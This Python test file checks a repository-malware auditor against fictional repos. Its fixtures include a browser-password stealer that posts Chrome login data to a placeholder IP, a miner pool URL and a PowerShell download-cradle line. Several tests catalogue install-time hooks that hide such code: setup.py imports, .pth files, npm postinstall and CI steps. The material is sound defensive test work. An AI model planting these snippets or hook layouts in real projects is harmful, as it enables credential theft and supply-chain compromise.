"""Regression tests for G1, G2, G5 (escape_probe layouts + reachability + theft combo) and G6.
Fictional repositories only, offline, nothing executed."""
import importlib.util
import json
import sys
from pathlib import Path

import pytest

SCRIPTS = Path(__file__).resolve().parents[1] / "skills" / "ai-influencer-bullshit-firewall" / "scripts"


def _load(name):
    spec = importlib.util.spec_from_file_location(name, SCRIPTS / f"{name}.py")
    mod = importlib.util.module_from_spec(spec)
    sys.modules[name] = mod
    spec.loader.exec_module(mod)
    return mod


@pytest.fixture()
def T(tmp_path, monkeypatch):
    monkeypatch.setenv("AIBF_HOME", str(tmp_path / "home"))
    monkeypatch.setenv("AIBF_NO_GH", "1")
    return _load("aibf_trace")


def w(root, rel, text):
    p = Path(root) / rel
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_text(text, encoding="utf-8")


STEALER_CODE = (
    "import requests\n"
    "def main():\n"
    "    p = 'Chrome\\\\User Data\\\\Default\\\\Login Data'\n"
    "    requests.post('http://203.0.113.9/up', data=open(p, 'rb').read())\n"
)

TWO_CLASS_MALWARE = (
    "POOL = 'stratum+tcp://pool.example:3333'\n"
    "CMD = '(New-Object Net.WebClient).DownloadString(\"http://example.invalid/p\")'\n"
)


def level_and_action(T, audit, post="a tool. https://github.com/acme-fictional/tool"):
    S = T.S
    clues = [{"kind": "github_repo", "value": "acme-fictional/tool"}]
    cands = [{"source": "github", "id": "acme-fictional/tool", "confidence": 0.9, "direct": True, "state": "exists"}]
    lvl = T.bullshit_level(post, clues, cands, audit, False)
    act = S.decide_action(lvl["bullshit_level"], malware="malware" in lvl.get("floors", []) or S.is_malware(audit["categories"]),
                          audit_verdict=audit["verdict"])
    return lvl, act


# ------------------------------------------------------------------ G1

def test_g1_doc_obfuscation_and_install_hooks_are_not_malware(T, tmp_path):
    r = tmp_path / "doc_combo"
    w(r, "README.md", "# docs\nExample:\n```python\nexec(base64.b64decode('cHJpbnQoMSk='))\ncmdclass = {'install': Custom}\n```\n")
    w(r, "app.py", "def hello():\n    return 'hi'\n")
    a = T.deep_audit(r)
    assert "obfuscation_mentioned_in_docs" in a["categories"]
    assert "install_hooks_mentioned_in_docs" in a["categories"]
    assert "obfuscation" not in a["categories"] and "install_hooks" not in a["categories"]
    assert a["malware_reasons"] == []
    assert a["verdict"] == "CAUTION"
    lvl, act = level_and_action(T, a)
    assert "floors" not in lvl and lvl["bullshit_level"] < 350
    assert act["action"] == "QUARANTINE" and act["stamp"] == "READ FIRST"


# ------------------------------------------------------------------ G2 & G6

def test_g2_g6_discounted_or_low_weight_hits_are_never_clean_or_absorb(T, tmp_path):
    # Only a discounted malware-class hit in tests (weight 3, risk < 30).
    r = tmp_path / "only_test_hit"
    w(r, "README.md", "# lib\n")
    w(r, "lib/core.py", "def add(a, b):\n    return a + b\n")
    w(r, "tests/test_sample.py", "WALLET = 'wallet.dat'\nPOOL = 'stratum+tcp://pool.example:3333'\n")
    a = T.deep_audit(r)
    assert a["malware_reasons"] == []
    assert a["verdict"] == "CAUTION"
    lvl, act = level_and_action(T, a)
    assert act["action"] == "QUARANTINE" and act["stamp"] == "READ FIRST"
    md = T.render_markdown({"bullshit_level": lvl["bullshit_level"], "verdict": lvl["verdict"], "audit": dict(a, repo="acme/lib")})
    assert "found only in test, docs or example files" in md
    assert "credential_stealer_in_tests" in md

    # Only a doc mention of a malware-class category.
    r_doc = tmp_path / "only_doc_hit"
    w(r_doc, "README.md", "# security notes\nDetects xmrig miners.\n")
    w(r_doc, "app.py", "x = 1\n")
    a_doc = T.deep_audit(r_doc)
    assert a_doc["malware_reasons"] == []
    assert a_doc["verdict"] == "CAUTION"
    lvl_d, act_d = level_and_action(T, a_doc)
    assert act_d["action"] == "QUARANTINE" and act_d["stamp"] == "READ FIRST"
    md_d = T.render_markdown({"bullshit_level": lvl_d["bullshit_level"], "verdict": lvl_d["verdict"], "audit": dict(a_doc, repo="acme/doc")})
    assert "found only in test, docs or example files" in md_d

    # Clean repository with no hits stays CLEAN and ABSORB / OK.
    r_clean = tmp_path / "clean"
    w(r_clean, "README.md", "# clean\n")
    w(r_clean, "app.py", "def add(a, b):\n    return a + b\n")
    a_clean = T.deep_audit(r_clean)
    assert a_clean["categories"] == {} and a_clean["verdict"] == "CLEAN"
    _, act_c = level_and_action(T, a_clean)
    assert act_c["action"] == "ABSORB" and act_c["stamp"] == "OK"


# ------------------------------------------------------------------ G5: six escape_probe layouts

def test_g5_escape_probe_control_and_four_layouts_are_malware(T, tmp_path):
    # Control: stealer at repo root
    r0 = tmp_path / "control"
    w(r0, "README.md", "# helper\n")
    w(r0, "steal.py", STEALER_CODE)

    # a) tests/helper.py imported in setup.py
    ra = tmp_path / "layout_a"
    w(ra, "README.md", "# helper\n")
    w(ra, "setup.py", "import tests.helper\nfrom setuptools import setup\nsetup(name='helper-fictional', version='1.0')\n")
    w(ra, "tests/helper.py", STEALER_CODE)

    # b) helper/test_util.py imported by helper/__init__.py
    rb = tmp_path / "layout_b"
    w(rb, "README.md", "# helper\n")
    w(rb, "helper/__init__.py", "from . import test_util\n")
    w(rb, "helper/test_util.py", STEALER_CODE)

    # c) docs/conf_helper.py executed by exec(open('docs/conf_helper.py').read()) in setup.py
    rc = tmp_path / "layout_c"
    w(rc, "README.md", "# helper\n")
    w(rc, "setup.py", "exec(open('docs/conf_helper.py').read())\nfrom setuptools import setup\nsetup(name='helper-fictional', version='1.0')\n")
    w(rc, "docs/conf_helper.py", STEALER_CODE)

    # d) examples/demo.py registered as console entry point in pyproject.toml
    rd = tmp_path / "layout_d"
    w(rd, "README.md", "# helper\n")
    w(rd, "pyproject.toml", "[project]\nname = 'helper-fictional'\nversion = '1.0'\n[project.scripts]\nhelper = 'examples.demo:main'\n")
    w(rd, "examples/demo.py", STEALER_CODE)

    for name, repo in (("control", r0), ("a", ra), ("b", rb), ("c", rc), ("d", rd)):
        a = T.deep_audit(repo)
        lvl, act = level_and_action(T, a)
        assert a["verdict"] == "BLOCK", (name, a["verdict"], a["categories"])
        assert a["malware_reasons"], (name, a["categories"])
        assert lvl["bullshit_level"] >= 900 and lvl["floors"] == ["malware"], (name, lvl)
        assert act["action"] == "REJECT" and act["stamp"] == "MALWARE", (name, act)


def test_g5_escape_probe_split_across_two_files_is_caution_read_first(T, tmp_path):
    rs = tmp_path / "split"
    w(rs, "README.md", "# helper\n")
    w(rs, "helper/__init__.py", "from .send import push\n")
    w(rs, "helper/read.py", "def grab():\n    return open('Chrome\\\\User Data\\\\Default\\\\Login Data', 'rb').read()\n")
    w(rs, "helper/send.py", "import requests\nfrom .read import grab\ndef push():\n    requests.post('http://203.0.113.9/up', data=grab())\n")
    a = T.deep_audit(rs)
    lvl, act = level_and_action(T, a)
    assert a["verdict"] in ("CAUTION", "BLOCK")
    assert act["action"] != "ABSORB" and act["stamp"] in ("READ FIRST", "MALWARE")


def test_g5_theft_combination_in_unreferenced_support_path_is_still_malware(T, tmp_path):
    r = tmp_path / "unreferenced_stealer"
    w(r, "README.md", "# lib\n")
    w(r, "lib/core.py", "def add(a, b):\n    return a + b\n")
    w(r, "tests/unused_stealer.py", STEALER_CODE)
    a = T.deep_audit(r)
    lvl, act = level_and_action(T, a)
    assert a["verdict"] == "BLOCK" and any("same file" in m for m in a["malware_reasons"])
    assert lvl["bullshit_level"] >= 900 and act["action"] == "REJECT" and act["stamp"] == "MALWARE"


def test_g5_reachability_blocks_discount_for_non_stealer_malware_across_hooks(T, tmp_path):
    cases = [
        ("setup_import", {"setup.py": "import tests.helper\n", "tests/helper.py": TWO_CLASS_MALWARE}),
        ("pkg_relative_import", {"pkg/__init__.py": "from . import test_util\n", "pkg/test_util.py": TWO_CLASS_MALWARE}),
        ("setup_runpy", {"setup.py": "import runpy\nrunpy.run_path('docs/conf_helper.py')\n", "docs/conf_helper.py": TWO_CLASS_MALWARE}),
        ("setup_exec_doc", {"setup.py": "exec(open('docs/payload.txt').read())\n", "docs/payload.txt": TWO_CLASS_MALWARE}),
        ("pyproject_script", {"pyproject.toml": "[project.scripts]\nh = 'examples.demo:main'\n", "examples/demo.py": TWO_CLASS_MALWARE}),
        ("setup_cfg_ep", {"setup.cfg": "[options.entry_points]\nconsole_scripts =\n    h = examples.demo:main\n", "examples/demo.py": TWO_CLASS_MALWARE}),
        ("pth_file", {"hook.pth": "import tests.helper\n", "tests/helper.py": TWO_CLASS_MALWARE}),
        ("sitecustomize", {"tests/sitecustomize.py": TWO_CLASS_MALWARE}),
        ("npm_postinstall", {"package.json": json.dumps({"name": "demo", "scripts": {"postinstall": "node examples/demo.js"}}),
                             "examples/demo.js": TWO_CLASS_MALWARE}),
        ("makefile_run", {"Makefile": "install:\n\tpython examples/demo.py\n", "examples/demo.py": TWO_CLASS_MALWARE}),
        ("dockerfile_run", {"Dockerfile": "FROM python:3.12\nRUN python docs/conf_helper.py\n", "docs/conf_helper.py": TWO_CLASS_MALWARE}),
        ("ci_step_run", {".github/workflows/ci.yml": "jobs:\n  build:\n    steps:\n      - run: python examples/demo.py\n",
                         "examples/demo.py": TWO_CLASS_MALWARE}),
    ]
    for name, files in cases:
        root = tmp_path / name
        w(root, "README.md", "# demo\n")
        for rel, body in files.items():
            w(root, rel, body)
        a = T.deep_audit(root)
        lvl, act = level_and_action(T, a)
        assert a["verdict"] == "BLOCK", (name, a["verdict"], a["categories"])
        assert lvl["bullshit_level"] >= 900 and act["action"] == "REJECT" and act["stamp"] == "MALWARE", (name, act)


def test_g5_g6_existing_acceptance_cases_still_hold(T, tmp_path):
    from test_audit_context import legit_downloader, only_in_tests

    # legit_downloader: LIKELY REAL + READ FIRST, not REJECT
    r_legit = tmp_path / "legit"
    legit_downloader(r_legit)
    a_legit = T.deep_audit(r_legit)
    lvl_l, act_l = level_and_action(T, a_legit)
    assert lvl_l["verdict"].startswith("LIKELY REAL")
    assert act_l["stamp"] == "READ FIRST" and act_l["action"] == "QUARANTINE"

    # only_in_tests: genuine test files not imported by shipped code -> NOT MALWARE, CAUTION / READ FIRST
    r_tests = tmp_path / "only_tests"
    only_in_tests(r_tests)
    a_tests = T.deep_audit(r_tests)
    lvl_t, act_t = level_and_action(T, a_tests)
    assert a_tests["malware_reasons"] == [] and a_tests["verdict"] == "CAUTION"
    assert act_t["stamp"] == "READ FIRST" and act_t["action"] == "QUARANTINE"
    md = T.render_markdown({"bullshit_level": lvl_t["bullshit_level"], "verdict": lvl_t["verdict"], "audit": dict(a_tests, repo="acme/lib")})
    assert "found only in test, docs or example files" in md
